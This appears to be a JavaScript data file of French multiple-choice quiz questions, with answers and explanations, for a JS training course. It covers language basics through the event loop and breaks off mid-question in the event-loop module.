// Formation JS — Données QCM
// 11 modules × 10 questions + 20 questions finales = 130 questions

const QUIZ_DATA = {
  '01': {
    titre: 'Les Bases',
    emoji: '🧱',
    couleur: '#f0c419',
    module: '01-bases',
    questions: [
      {
        q: "Quelle déclaration interdit la réassignation d'une variable ?",
        options: ["var", "let", "const", "static"],
        correct: 2,
        explication: "`const` empêche la réassignation. Attention : pour les objets et tableaux, le contenu peut quand même être modifié. `var` et `let` permettent la réassignation."
      },
      {
        q: "Que retourne `typeof null` en JavaScript ?",
        options: ['"null"', '"undefined"', '"object"', '"boolean"'],
        correct: 2,
        explication: "C'est un bug historique de JS jamais corrigé pour compatibilité. `typeof null` retourne `\"object\"` alors que `null` n'est pas un objet."
      },
      {
        q: "Parmi ces valeurs, laquelle est \"falsy\" ?",
        options: ['"0"', '[]', '0', '{}'],
        correct: 2,
        explication: "Les valeurs falsy : `false`, `0`, `\"\"`, `null`, `undefined`, `NaN`. La chaîne `\"0\"`, les tableaux et objets vides sont truthy."
      },
      {
        q: "Que vaut `\"5\" + 3` ?",
        options: ["8", '"53"', '"8"', "NaN"],
        correct: 1,
        explication: "L'opérateur `+` avec une chaîne provoque une concaténation. `\"5\" + 3 = \"53\"`. Pour additionner : `Number(\"5\") + 3 = 8`."
      },
      {
        q: "Quelle boucle s'exécute toujours au moins une fois ?",
        options: ["for", "while", "do...while", "for...of"],
        correct: 2,
        explication: "`do...while` exécute le bloc d'abord, puis vérifie la condition. Elle s'exécute donc au moins une fois même si la condition est fausse dès le départ."
      },
      {
        q: "Que fait l'opérateur `??` (nullish coalescing) ?",
        options: [
          "Retourne la valeur de gauche si elle est truthy",
          "Retourne la valeur de droite si la gauche est null ou undefined",
          "Compare deux valeurs strictement",
          "Convertit une valeur en booléen"
        ],
        correct: 1,
        explication: "`??` ne réagit qu'à `null` et `undefined`, contrairement à `||` qui réagit à toutes les valeurs falsy (0, \"\", false...)."
      },
      {
        q: "Quelle est la portée d'une variable `let` déclarée dans un bloc `{}` ?",
        options: ["Globale", "Toute la fonction", "Uniquement le bloc `{}`", "Le fichier entier"],
        correct: 2,
        explication: "`let` et `const` ont une portée de bloc (block scope). Elles ne sont pas accessibles en dehors du `{}` où elles sont déclarées."
      },
      {
        q: "Que retourne `typeof undefined` ?",
        options: ['"null"', '"void"', '"object"', '"undefined"'],
        correct: 3,
        explication: "`typeof undefined` retourne la chaîne `\"undefined\"`. Variable déclarée mais non initialisée = `undefined`."
      },
      {
        q: "Comment écrire un ternaire pour retourner \"pair\" ou \"impair\" ?",
        options: [
          'n % 2 == 0 ? "pair" : "impair"',
          'if n % 2 == 0 then "pair" else "impair"',
          'n % 2 == 0 -> "pair" : "impair"',
          '(n % 2 == 0) then "pair" else "impair"'
        ],
        correct: 0,
        explication: "Syntaxe ternaire : `condition ? valeurSiVrai : valeurSiFaux`. C'est une expression (retourne une valeur), contrairement à `if/else`."
      },
      {
        q: "Quelle est la différence entre `==` et `===` ?",
        options: [
          "Aucune différence, ce sont des synonymes",
          "`==` compare valeur et type, `===` compare seulement la valeur",
          "`===` compare valeur et type, `==` fait de la coercition de type",
          "`===` est réservé aux objets, `==` aux primitives"
        ],
        correct: 2,
        explication: "`===` (strict) compare valeur ET type sans conversion. `==` peut convertir les types : `0 == false` est `true`, mais `0 === false` est `false`."
      }
    ]
  },

  '02': {
    titre: 'Fonctions Avancées',
    emoji: '⚙️',
    couleur: '#3fb950',
    module: '02-fonctions',
    questions: [
      {
        q: "Qu'est-ce qu'une closure ?",
        options: [
          "Une fonction sans paramètres",
          "Une fonction qui retourne undefined",
          "Une fonction qui mémorise et accède aux variables de son scope parent, même après son exécution",
          "Une fonction anonyme déclarée dans un objet"
        ],
        correct: 2,
        explication: "Une closure se souvient du scope dans lequel elle a été créée. Les fonctions internes accèdent aux variables de la fonction externe, même après que celle-ci ait terminé."
      },
      {
        q: "Que vaut `this` dans une arrow function ?",
        options: [
          "L'objet window",
          "undefined",
          "Le `this` lexical du contexte parent (là où elle est définie)",
          "L'objet courant dans lequel elle est appelée"
        ],
        correct: 2,
        explication: "Les arrow functions n'ont pas leur propre `this`. Elles héritent du `this` du scope parent (this lexical). C'est pourquoi elles sont utiles dans les callbacks."
      },
      {
        q: "Qu'est-ce qu'une Higher Order Function (HOF) ?",
        options: [
          "Une fonction très longue avec beaucoup de code",
          "Une fonction qui prend une autre fonction en paramètre ou en retourne une",
          "Une fonction récursive avec plus de 3 niveaux",
          "Une fonction définie en haut du fichier"
        ],
        correct: 1,
        explication: "Une HOF traite les fonctions comme des valeurs. Exemples : `map`, `filter`, `reduce`, `addEventListener` — tous reçoivent une fonction en argument."
      },
      {
        q: "Que fait `...args` dans `function f(...args)` ?",
        options: [
          "Copie les arguments dans un objet",
          "Fusionne deux tableaux",
          "Collecte tous les arguments restants dans un vrai tableau",
          "Itère automatiquement sur les arguments"
        ],
        correct: 2,
        explication: "Le paramètre rest `...args` collecte tous les arguments dans un vrai `Array`. Contrairement à `arguments` qui est un objet array-like non disponible dans les arrow functions."
      },
      {
        q: "Quelle est la forme raccourcie (implicit return) d'une arrow function ?",
        options: [
          "const f = x => { return x * 2 }",
          "const f = x => x * 2",
          "const f = (x) -> x * 2",
          "const f = x: x * 2"
        ],
        correct: 1,
        explication: "Si le corps est une seule expression, on peut omettre `{}` et `return`. `x => x * 2` est équivalent à `x => { return x * 2; }`."
      },
      {
        q: "Qu'est-ce que le hoisting des `function` déclarées ?",
        options: [
          "La fonction est exécutée immédiatement",
          "La déclaration ET le corps sont remontés en haut du scope — utilisables avant leur ligne",
          "Seulement le nom est remonté, pas le corps",
          "La fonction est copiée dans chaque scope"
        ],
        correct: 1,
        explication: "Les `function declaration` sont entièrement hoistées : tu peux appeler `maFn()` avant sa déclaration. Contrairement aux `const f = () => {}` où la variable est en TDZ (Temporal Dead Zone)."
      },
      {
        q: "Que retourne `f()` avec `const f = (x = 10) => x * 2` ?",
        options: ["NaN", "0", "undefined", "20"],
        correct: 3,
        explication: "Quand aucun argument n'est passé, le paramètre par défaut `x = 10` est utilisé. Donc `f()` = `10 * 2 = 20`."
      },
      {
        q: "Qu'est-ce que le currying ?",
        options: [
          "Appeler une fonction avec trop d'arguments",
          "Transformer une fonction f(a, b) en f(a)(b) — une suite de fonctions à un argument",
          "Une technique de débogage des fonctions récursives",
          "Une fonction qui retourne toujours null"
        ],
        correct: 1,
        explication: "Le currying transforme `add(a, b)` en `add(a)(b)`. Cela permet la composition fonctionnelle et la création de fonctions partiellement appliquées."
      },
      {
        q: "Quelle différence entre l'objet `arguments` et le paramètre rest `...args` ?",
        options: [
          "Aucune différence",
          "`arguments` est un vrai tableau, `...args` est un objet",
          "`arguments` n'est pas disponible dans les arrow functions, `...args` oui",
          "`arguments` ne contient que les premiers arguments"
        ],
        correct: 2,
        explication: "`arguments` est un objet array-like disponible dans les fonctions classiques mais PAS dans les arrow functions. `...args` crée un vrai `Array` et fonctionne partout."
      },
      {
        q: "Qu'est-ce qu'une IIFE ?",
        options: [
          "Une fonction importée d'un module externe",
          "Une fonction définie et exécutée immédiatement dans la même expression",
          "Une fonction infinie qui se rappelle",
          "Une fonction avec une interface graphique"
        ],
        correct: 1,
        explication: "IIFE = Immediately Invoked Function Expression. Syntaxe : `(function() { ... })()`. Elle crée un scope isolé et s'exécute une seule fois immédiatement."
      }
    ]
  },

  '03': {
    titre: 'Tableaux & Objets',
    emoji: '📦',
    couleur: '#79c0ff',
    module: '03-tableaux-objets',
    questions: [
      {
        q: "Que retourne `[1, 2, 3].map(x => x * 2)` ?",
        options: ["[1, 2, 3]", "[2, 4, 6]", "6", "undefined"],
        correct: 1,
        explication: "`map` crée un NOUVEAU tableau en appliquant une fonction à chaque élément. L'original n'est pas modifié."
      },
      {
        q: "Que retourne `[1, 2, 3, 4].filter(x => x % 2 === 0)` ?",
        options: ["[1, 3]", "[2, 4]", "[false, true, false, true]", "2"],
        correct: 1,
        explication: "`filter` crée un nouveau tableau contenant uniquement les éléments pour lesquels la fonction retourne `true`. Ici les nombres pairs."
      },
      {
        q: "Que retourne `[1, 2, 3].reduce((acc, x) => acc + x, 0)` ?",
        options: ["[6]", "0", "6", "NaN"],
        correct: 2,
        explication: "`reduce` accumule : 0+1=1, 1+2=3, 3+3=6. Il retourne une valeur unique (pas un tableau). Le `0` est la valeur initiale de l'accumulateur."
      },
      {
        q: "Comment déstructurer `nom` et `age` depuis `const p = { nom: 'Alice', age: 30 }` ?",
        options: [
          "const nom, age = p",
          "const [nom, age] = p",
          "const { nom, age } = p",
          "const nom = p[0]; const age = p[1]"
        ],
        correct: 2,
        explication: "La déstructuration d'objet utilise `{}` et les noms doivent correspondre aux propriétés de l'objet."
      },
      {
        q: "Que fait `const [premier, ...reste] = [1, 2, 3, 4]` ?",
        options: [
          "premier = [1,2,3,4], reste = []",
          "premier = 1, reste = [2, 3, 4]",
          "premier = [1], reste = [2,3,4]",
          "Erreur de syntaxe"
        ],
        correct: 1,
        explication: "Déstructuration avec rest : `premier` reçoit 1, et `...reste` collecte le reste dans un tableau [2, 3, 4]."
      },
      {
        q: "Quelle méthode trouve le PREMIER élément satisfaisant une condition ?",
        options: [
          "[].filter(fn)[0]",
          "[].find(fn)",
          "[].search(fn)",
          "[].get(fn)"
        ],
        correct: 1,
        explication: "`find` retourne le premier élément (pas un tableau) qui satisfait la condition, ou `undefined` si aucun. `filter` retourne un tableau de TOUS les éléments correspondants."
      },
      {
        q: "Quelle est la différence entre `some` et `every` ?",
        options: [
          "Aucune, ce sont des synonymes",
          "`some` : au moins UN élément satisfait la condition. `every` : TOUS le font",
          "`every` : au moins UN, `some` : tous",
          "`some` retourne le nombre d'éléments, `every` un booléen"
        ],
        correct: 1,
        explication: "`some` = OU logique. `every` = ET logique. `[1,2,3].some(x => x > 2)` → true. `[1,2,3].every(x => x > 2)` → false."
      },
      {
        q: "Comment créer une copie superficielle d'un objet `obj` ?",
        options: [
          "const copy = obj",
          "const copy = Object.copy(obj)",
          "const copy = { ...obj }",
          "const copy = obj.clone()"
        ],
        correct: 2,
        explication: "Le spread `{ ...obj }` crée une nouvelle référence avec les propriétés copiées (copie superficielle). `const copy = obj` ne copie pas — les deux variables pointent vers le même objet."
      },
      {
        q: "Que retourne `Object.entries({ a: 1, b: 2 })` ?",
        options: [
          '["a", "b"]',
          "[1, 2]",
          '[["a", 1], ["b", 2]]',
          "{ a: 1, b: 2 }"
        ],
        correct: 2,
        explication: "`Object.entries()` retourne un tableau de paires `[clé, valeur]`. Très utile pour itérer sur un objet avec `for...of` ou le transformer avec `map`."
      },
      {
        q: "Comment ajouter `ville: 'Paris'` à `const p = { nom: 'Alice' }` SANS modifier l'original ?",
        options: [
          "p.ville = 'Paris'",
          "const p2 = { ...p, ville: 'Paris' }",
          "Object.add(p, 'ville', 'Paris')",
          "p = { ...p, ville: 'Paris' }"
        ],
        correct: 1,
        explication: "Le spread `{ ...p, ville: 'Paris' }` crée un NOUVEL objet. `p.ville = 'Paris'` modifie l'original (mutation, à éviter avec `const`)."
      }
    ]
  },

  '04': {
    titre: 'DOM & Browser',
    emoji: '🌐',
    couleur: '#f0c419',
    module: '04-dom',
    questions: [
      {
        q: "Quelle méthode retourne TOUS les éléments correspondant à un sélecteur CSS ?",
        options: ["getElementById", "querySelector", "querySelectorAll", "getElementsByClass"],
        correct: 2,
        explication: "`querySelectorAll` retourne une `NodeList` de tous les éléments correspondants. `querySelector` retourne seulement le premier."
      },
      {
        q: "Pourquoi préférer `textContent` à `innerHTML` pour des données utilisateur ?",
        options: [
          "textContent est plus rapide",
          "innerHTML fonctionne seulement avec des balises",
          "textContent échappe automatiquement le HTML, évitant les injections XSS",
          "textContent supporte les emojis, innerHTML non"
        ],
        correct: 2,
        explication: "`textContent` traite tout comme texte brut. `innerHTML` interprète le HTML — si la donnée contient `<script>`, il sera exécuté. Toujours `textContent` pour du contenu utilisateur."
      },
      {
        q: "Qu'est-ce que la délégation d'événements ?",
        options: [
          "Ajouter un écouteur sur chaque élément individuel",
          "Attacher un écouteur sur un parent commun et filtrer via `event.target`",
          "Copier un événement d'un élément à un autre",
          "Désactiver un événement temporairement"
        ],
        correct: 1,
        explication: "La délégation utilise le bubbling. Au lieu de N listeners sur N éléments, un seul sur le parent. Plus efficace et fonctionne pour les éléments ajoutés dynamiquement."
      },
      {
        q: "Que fait `event.preventDefault()` ?",
        options: [
          "Arrête la propagation de l'événement vers les parents",
          "Supprime l'élément du DOM",
          "Empêche le comportement par défaut du navigateur (soumission de formulaire, navigation...)",
          "Remet les valeurs du formulaire à zéro"
        ],
        correct: 2,
        explication: "`preventDefault()` empêche l'action par défaut. `stopPropagation()` empêche le bubbling. Ce sont deux choses différentes."
      },
      {
        q: "Comment ajouter la classe `actif` à un élément `el` sans écraser les autres classes ?",
        options: [
          "el.class += ' actif'",
          "el.className = 'actif'",
          "el.classList.add('actif')",
          "el.addClassName('actif')"
        ],
        correct: 2,
        explication: "`classList.add()` ajoute la classe sans écraser les autres. `el.className = 'actif'` remplacerait TOUTES les classes existantes."
      },
      {
        q: "Quel événement attend que le DOM soit chargé (sans attendre les images) ?",
        options: ["window.onload", "document.onready", "DOMContentLoaded", "document.onload"],
        correct: 2,
        explication: "`DOMContentLoaded` se déclenche quand le HTML est parsé, sans attendre images/CSS. `window.load` attend tout (images, styles, scripts...)."
      },
      {
        q: "Comment lire `data-user-id=\"42\"` sur un élément `el` ?",
        options: [
          "el.getAttribute('data-user-id') seulement",
          "el.dataset.userId seulement",
          "el.data['user-id']",
          "Les deux : getAttribute et el.dataset.userId fonctionnent"
        ],
        correct: 3,
        explication: "`getAttribute('data-user-id')` et `el.dataset.userId` (camelCase automatique) fonctionnent tous les deux. `dataset` est plus pratique."
      },
      {
        q: "Qu'est-ce que le \"bubbling\" d'événements ?",
        options: [
          "L'événement se propage de la racine vers l'élément cible (capture)",
          "L'événement se propage de l'élément cible vers ses parents jusqu'à `document`",
          "L'événement est annulé après le premier handler",
          "L'événement est copié sur tous les frères de l'élément"
        ],
        correct: 1,
        explication: "Le bubbling remonte l'événement de la cible vers ses parents. C'est ce mécanisme qui rend la délégation d'événements possible."
      },
      {
        q: "Comment créer un `<div>` avec le texte 'Bonjour' et l'ajouter dans `<body>` ?",
        options: [
          "document.body.innerHTML += '<div>Bonjour</div>'",
          "const d = document.createElement('div'); d.textContent = 'Bonjour'; document.body.appendChild(d)",
          "document.body.addElement('div', 'Bonjour')",
          "new Element('div', 'Bonjour').appendTo(document.body)"
        ],
        correct: 1,
        explication: "`createElement` + `textContent` + `appendChild`. `innerHTML +=` re-parse tout le DOM et détruit les event listeners existants sur les enfants."
      },
      {
        q: "Que fait `localStorage.setItem('k', JSON.stringify(obj))` ?",
        options: [
          "Envoie l'objet vers un serveur",
          "Sauvegarde l'objet en mémoire RAM",
          "Convertit l'objet en chaîne JSON et le persiste dans le stockage local du navigateur",
          "Crée une variable globale accessible partout"
        ],
        correct: 2,
        explication: "localStorage ne stocke que des chaînes. `JSON.stringify()` sérialise l'objet. `JSON.parse()` fait l'inverse à la lecture. Les données survivent au rechargement de page."
      }
    ]
  },

  '05': {
    titre: 'Asynchrone',
    emoji: '⏳',
    couleur: '#79c0ff',
    module: '05-async',
    questions: [
      {
        q: "Quels sont les 3 états possibles d'une Promise ?",
        options: [
          "start, running, done",
          "pending, fulfilled, rejected",
          "loading, success, error",
          "init, resolve, reject"
        ],
        correct: 1,
        explication: "`pending` (en attente), `fulfilled` (résolue), `rejected` (rejetée). Une Promise settled ne change plus d'état."
      },
      {
        q: "Que fait `await` dans une fonction `async` ?",
        options: [
          "Bloque tout le thread JavaScript",
          "Met en pause la fonction async en attendant la Promise, sans bloquer le reste du thread",
          "Convertit une Promise en valeur synchrone définitivement",
          "Exécute le code suivant dans un setTimeout"
        ],
        correct: 1,
        explication: "`await` suspend la fonction `async` jusqu'à la résolution de la Promise, mais libère le thread pour d'autres tâches. Ce n'est pas un vrai blocage."
      },
      {
        q: "Comment gérer les erreurs avec `async/await` ?",
        options: [
          ".catch() uniquement — try/catch ne fonctionne pas",
          "try/catch autour des await",
          "if/else après chaque await",
          "Les erreurs sont ignorées automatiquement"
        ],
        correct: 1,
        explication: "Dans une fonction `async`, `try/catch` autour des `await` capture les rejections de Promise comme des exceptions synchrones."
      },
      {
        q: "Que fait `Promise.all([p1, p2, p3])` ?",
        options: [
          "Exécute les promises en séquence",
          "Retourne la première promise résolue",
          "Lance toutes en parallèle, attend que TOUTES soient résolues — rejette dès qu'UNE échoue",
          "Retourne la promise la plus rapide"
        ],
        correct: 2,
        explication: "`Promise.all` : parallèle + fast-fail. Si une seule rejette, tout rejette. Pour attendre toutes (succès ou échec) : `Promise.allSettled`. Pour la plus rapide : `Promise.race`."
      },
      {
        q: "Que retourne `fetch('url')` directement ?",
        options: [
          "Les données JSON directement",
          "Une Promise qui se résout avec un objet Response",
          "Un objet XMLHttpRequest",
          "undefined"
        ],
        correct: 1,
        explication: "`fetch` retourne une `Promise<Response>`. Pour obtenir le JSON : `await res.json()` ou `.then(r => r.json())` — qui retourne lui-même une Promise."
      },
      {
        q: "Quand les callbacks `.then()` d'une Promise sont-ils exécutés ?",
        options: [
          "Immédiatement, de façon synchrone",
          "Dans la microtask queue — après le code synchrone courant",
          "Dans la macrotask queue, comme setTimeout",
          "Jamais si la Promise est déjà résolue"
        ],
        correct: 1,
        explication: "Les `.then()` vont dans la **microtask queue**. Ils s'exécutent après le code synchrone mais AVANT les macrotasks (setTimeout, setInterval)."
      },
      {
        q: "Différence entre `Promise.all` et `Promise.allSettled` ?",
        options: [
          "Aucune différence",
          "`all` échoue si une rejette. `allSettled` attend toutes et retourne tous les résultats (succès ou échec)",
          "`allSettled` est plus rapide",
          "`all` pour les tableaux, `allSettled` pour les objets"
        ],
        correct: 1,
        explication: "`allSettled` ne rejette jamais : retourne `[{ status: 'fulfilled', value } | { status: 'rejected', reason }]`. Utile quand chaque résultat doit être traité indépendamment."
      },
      {
        q: "Conversion en async/await : `getData().then(d => console.log(d)).catch(e => console.error(e))`",
        options: [
          "async function f() { const d = getData(); console.log(d); }",
          "async function f() { try { const d = await getData(); console.log(d); } catch(e) { console.error(e); } }",
          "function f() { await getData().then(d => console.log(d)); }",
          "async function f() { const d = await getData; console.log(d); }"
        ],
        correct: 1,
        explication: "Fonction `async`, `await` devant l'appel (avec parenthèses), `try/catch` pour les erreurs. `await getData` sans `()` ne fonctionne pas."
      },
      {
        q: "Pourquoi ne pas utiliser `await` dans un `forEach` ?",
        options: [
          "forEach ne supporte pas les fonctions async",
          "forEach lance les callbacks sans attendre leurs Promises — les await ne bloquent pas comme attendu",
          "Ça crée une fuite mémoire",
          "Incompatibilité syntaxique"
        ],
        correct: 1,
        explication: "Pour des appels async en séquence : `for...of`. Pour en parallèle : `Promise.all(tableau.map(async fn))`. `forEach` n'attend pas les Promises."
      },
      {
        q: "Que fait le bloc `finally` dans une Promise ?",
        options: [
          "S'exécute seulement si la Promise échoue",
          "Remplace catch pour les erreurs critiques",
          "S'exécute toujours, que la Promise soit résolue ou rejetée",
          "Met fin à la chaîne de Promises"
        ],
        correct: 2,
        explication: "`finally` s'exécute dans tous les cas. Utile pour le nettoyage : masquer un loader, fermer une connexion, libérer des ressources."
      }
    ]
  },

  '06': {
    titre: 'Modules & Classes',
    emoji: '🏗️',
    couleur: '#d2a8ff',
    module: '06-modules-classes',
    questions: [
      {
        q: "Que fait `extends` dans une classe ?",
        options: [
          "Ajoute des méthodes à une classe existante",
          "Crée une sous-classe qui hérite des propriétés et méthodes de la classe parent",
          "Copie une classe dans une nouvelle variable",
          "Importe une classe depuis un module"
        ],
        correct: 1,
        explication: "`extends` établit l'héritage. La sous-classe hérite de toutes les méthodes du parent et peut les surcharger ou en ajouter."
      },
      {
        q: "À quoi sert `super()` dans le constructor d'une sous-classe ?",
        options: [
          "Appelle la méthode `init()` du parent",
          "Appelle le constructor de la classe parente et initialise `this`",
          "Accède à une méthode statique du parent",
          "Crée une copie de l'instance parente"
        ],
        correct: 1,
        explication: "`super()` DOIT être appelé avant d'utiliser `this` dans un constructor de sous-classe. Il initialise correctement l'instance via le parent."
      },
      {
        q: "Que signifie le préfixe `#` dans une classe ? (ex: `#password`)",
        options: [
          "La propriété est statique",
          "La propriété est accessible uniquement depuis les instances",
          "La propriété est privée — inaccessible en dehors de la classe",
          "C'est un commentaire"
        ],
        correct: 2,
        explication: "`#` déclare un champ privé (Private class field). Inaccessible depuis l'extérieur. `instance.#password` depuis l'extérieur lève une SyntaxError — vraie encapsulation."
      },
      {
        q: "Différence entre une méthode `static` et une méthode d'instance ?",
        options: [
          "Aucune différence",
          "Les méthodes static s'appellent sur la CLASSE (`MaClasse.fn()`), pas sur une instance",
          "Les méthodes static sont plus rapides",
          "Les méthodes static ne peuvent pas avoir de paramètres"
        ],
        correct: 1,
        explication: "`static` : appartient à la classe, pas aux instances. `MaClasse.methodeStatique()`. Exemple : `Contact.valider(data)` — méthode utilitaire sans besoin d'instance."
      },
      {
        q: "Comment définir un getter pour une propriété calculée `nomComplet` ?",
        options: [
          "getNomComplet() { return this.prenom + ' ' + this.nom; }",
          "get nomComplet() { return this.prenom + ' ' + this.nom; }",
          "nomComplet = () => this.prenom + ' ' + this.nom",
          "property nomComplet { return this.prenom + this.nom; }"
        ],
        correct: 1,
        explication: "Le mot-clé `get` crée un getter. Il s'utilise comme une propriété (`instance.nomComplet`), pas une méthode. Très utile pour les valeurs calculées."
      },
      {
        q: "Différence entre `export default` et `export` nommé ?",
        options: [
          "Aucune différence",
          "`export default` : un seul par fichier, importé sans `{}`. Named : plusieurs possibles, importés avec `{}`",
          "`export default` est plus performant",
          "`export` nommé ne fonctionne pas avec les classes"
        ],
        correct: 1,
        explication: "Un fichier a au maximum UN `export default` (importé avec n'importe quel nom). Les named exports sont importés avec `{}` en respectant le nom exact."
      },
      {
        q: "Comment importer seulement `filter` depuis `utils.js` ?",
        options: [
          "import utils.filter from './utils.js'",
          "import { filter } from './utils.js'",
          "import filter from './utils.js'",
          "require('./utils.js').filter"
        ],
        correct: 1,
        explication: "Les `{}` importent un named export spécifique. Sans accolades, c'est un import default. `import filter from` importerait l'export default."
      },
      {
        q: "Que fait `instanceof` ?",
        options: [
          "Vérifie si une propriété existe dans un objet",
          "Vérifie si un objet a été créé avec un certain constructeur/classe",
          "Compte le nombre d'instances d'une classe",
          "Vérifie si une classe en étend une autre"
        ],
        correct: 1,
        explication: "`monChat instanceof Animal` retourne `true` si `monChat` a été créé avec `new Animal()` ou une sous-classe d'`Animal`."
      },
      {
        q: "Les champs privés `#` apparaissent-ils dans `Object.keys()` ou `JSON.stringify()` ?",
        options: [
          "Oui, avec un préfixe spécial",
          "Oui, si on utilise Reflect.ownKeys()",
          "Non, ils sont totalement invisibles depuis l'extérieur",
          "Seulement dans JSON.stringify()"
        ],
        correct: 2,
        explication: "Les champs `#` sont véritablement privés — absents de `Object.keys()`, `JSON.stringify()`, `Reflect.ownKeys()`. Seul le code DANS la classe peut y accéder."
      },
      {
        q: "Quelle est la bonne façon de valider des données avant une instanciation ?",
        options: [
          "Ajouter un `if` dans le code appelant avant `new`",
          "Lancer une Error dans le `constructor` ou via une méthode `static valider(data)`",
          "Modifier la donnée après l'instanciation",
          "Utiliser `try/catch` autour du `new` seulement"
        ],
        correct: 1,
        explication: "Lancer une `Error` dans le constructor si les données sont invalides est une pratique propre. Une méthode `static valider(data)` permet une meilleure séparation des responsabilités."
      }
    ]
  },

  '07': {
    titre: 'Outils & Environnement',
    emoji: '🔧',
    couleur: '#f78166',
    module: '07-outils',
    questions: [
      {
        q: "Que contient le fichier `package.json` ?",
        options: [
          "Le code source du projet",
          "Les métadonnées du projet, les dépendances et les scripts npm",
          "La configuration du serveur web",
          "Les variables d'environnement"
        ],
        correct: 1,
        explication: "`package.json` décrit le projet : nom, version, scripts, et les dépendances (`dependencies` pour prod, `devDependencies` pour dev uniquement)."
      },
      {
        q: "Différence entre `dependencies` et `devDependencies` ?",
        options: [
          "Aucune différence, c'est juste une convention",
          "`dependencies` : nécessaires en prod. `devDependencies` : uniquement pour le dev (tests, build tools)",
          "`devDependencies` s'installent globalement",
          "`dependencies` avec `npm install`, `devDependencies` avec `npm dev`"
        ],
        correct: 1,
        explication: "En prod (`npm install --omit=dev`), seules les `dependencies` sont installées. ESLint, Vitest, Vite... vont dans `devDependencies`."
      },
      {
        q: "Que fait `npm run build` ?",
        options: [
          "Installe les dépendances",
          "Lance les tests",
          "Exécute le script `build` défini dans package.json (compile/optimise le code)",
          "Publie le package sur npm"
        ],
        correct: 2,
        explication: "`npm run <nom>` exécute le script correspondant dans `scripts` de package.json. Le contenu est défini par le développeur (souvent `vite build` ou `webpack`)."
      },
      {
        q: "Pourquoi commiter `package-lock.json` dans git ?",
        options: [
          "C'est obligatoire, git le fait automatiquement",
          "Pour que tous les développeurs aient exactement les mêmes versions de dépendances",
          "Pour éviter d'installer les dépendances",
          "package-lock.json ne doit pas être commité"
        ],
        correct: 1,
        explication: "`package-lock.json` verrouille les versions exactes de toutes les dépendances (et sous-dépendances). Sans lui, les versions peuvent différer selon le moment d'installation."
      },
      {
        q: "Comment importer TOUTES les exportations d'un module sous un namespace ?",
        options: [
          "import * from './utils.js'",
          "import * as utils from './utils.js'",
          "import { * } from './utils.js'",
          "import all from './utils.js'"
        ],
        correct: 1,
        explication: "`import * as utils from './utils.js'` importe tout sous l'objet `utils`. Accès ensuite : `utils.maFonction()`."
      },
      {
        q: "Pourquoi mettre `node_modules/` dans `.gitignore` ?",
        options: [
          "Git ne supporte pas les dossiers volumineux",
          "node_modules peut peser des centaines de Mo — recréable avec `npm install` depuis package.json",
          "Pour des raisons de licence",
          "node_modules est automatiquement ignoré par git"
        ],
        correct: 1,
        explication: "`node_modules/` peut contenir des milliers de fichiers. Il est régénéré par `npm install`. Le commiter serait une très mauvaise pratique."
      },
      {
        q: "Quelle syntaxe utilise Node.js par défaut (CommonJS) ?",
        options: [
          "import/export",
          "require/module.exports",
          "include/define",
          "load/export"
        ],
        correct: 1,
        explication: "Node.js utilise CommonJS par défaut : `const x = require('./m')` et `module.exports = { fn }`. ES6 modules avec `\"type\": \"module\"` dans package.json ou extension `.mjs`."
      },
      {
        q: "Que fait `npx` devant une commande ?",
        options: [
          "Installe le package globalement",
          "Exécute un binaire npm sans l'installer globalement (télécharge temporairement si besoin)",
          "Lance le package en mode développement",
          "Met à jour le package"
        ],
        correct: 1,
        explication: "`npx create-react-app mon-app` télécharge et exécute sans installation globale. Pratique pour les outils utilisés rarement."
      },
      {
        q: "À quoi sert `.gitignore` ?",
        options: [
          "Lister les fichiers à commiter",
          "Configurer git pour un projet",
          "Lister les fichiers/dossiers que git doit ignorer",
          "Définir les collaborateurs du projet"
        ],
        correct: 2,
        explication: "`.gitignore` contient les patterns des fichiers à ne pas versionner : `node_modules/`, `.env`, `dist/`, fichiers de build, secrets..."
      },
      {
        q: "Comment exécuter un fichier JS avec Node.js ?",
        options: [
          "npm start fichier.js",
          "node fichier.js",
          "js fichier.js",
          "run fichier.js"
        ],
        correct: 1,
        explication: "`node fichier.js` exécute dans l'environnement Node.js (pas de DOM, mais accès au système de fichiers, réseau, etc.)."
      }
    ]
  },

  '08': {
    titre: 'Event Loop',
    emoji: '⚡',
    couleur: '#79c0ff',
    module: '08-event-loop',
    questions: [
      {
        q: "Ordre d'exécution :\nconsole.log('A');\nsetTimeout(() => console.log('B'), 0);\nPromise.resolve().then(() => console.log('C'));\nconsole.log('D');",
        options: ["A, B, C, D", "A, D, B, C", "A, D, C, B", "A, C, D, B"],
        correct: 2,
        explication: "Synchrone (A, D) → microtasks (C — Promise) → macrotasks (B — setTimeout). Les Promises passent AVANT setTimeout."
      },
      {
        q: "Qu'est-ce que la Call Stack ?",
        options: [
          "Une liste de toutes les fonctions définies",
          "Une structure LIFO qui trace les fonctions en cours d'exécution",
          "Une file d'attente pour les fonctions asynchrones",
          "Le registre des erreurs JavaScript"
        ],
        correct: 1,
        explication: "Call Stack = pile LIFO. Quand une fonction est appelée, elle est empilée. Quand elle retourne, elle est dépilée. Un seul thread : une fonction à la fois."
      },
      {
        q: "Différence entre microtasks et macrotasks ?",
        options: [
          "Les microtasks sont plus petites",
          "Les microtasks (Promises) s'exécutent AVANT les macrotasks (setTimeout) — après chaque tâche synchrone",
          "Les macrotasks ont priorité",
          "Ce sont deux noms pour la même chose"
        ],
        correct: 1,
        explication: "Après chaque tâche synchrone, la microtask queue est vidée ENTIÈREMENT avant la prochaine macrotask. Promise > setTimeout."
      },
      {
        q: "Pourquoi `setTimeout(fn, 0)` ne s'exécute pas immédiatement ?",
        options: [
          "C'est un bug navigateur",
          "0ms est arrondi à 4ms par le navigateur",
          "fn est une macrotask — elle attend que la Call Stack soit vide ET les microtasks épuisées",
          "setTimeout nécessite toujours un minimum de 16ms"
        ],
        correct: 2,
        explication: "Même à 0ms, `setTimeout` place le callback dans la macrotask queue. Il attend : 1) Call Stack vide, 2) toutes les microtasks exécutées."
      },
      {
        q: "JavaScript est-il vraiment single-threaded ?",
        options: [
          "Non, il utilise plusieurs threads nativement",
          "Oui, même les Web Workers partagent le même thread",
          "Oui pour le moteur JS. Les Web Workers créent des threads séparés SANS mémoire partagée",
          "Non, les Promises s'exécutent dans un thread séparé"
        ],
        correct: 2,
        explication: "Le moteur JS est single-threaded. Les Web Workers ont leurs propres threads mais communiquent uniquement par messages (pas de mémoire partagée). Les Promises ne créent pas de threads."
      },
      {
        q: "Qu'est-ce que la task queue (callback queue) ?",
        options: [
          "La liste des fonctions définies dans le code",
          "Une file FIFO où les macrotasks (setTimeout, events...) attendent que la Call Stack soit libre",
          "La pile de toutes les Promises",
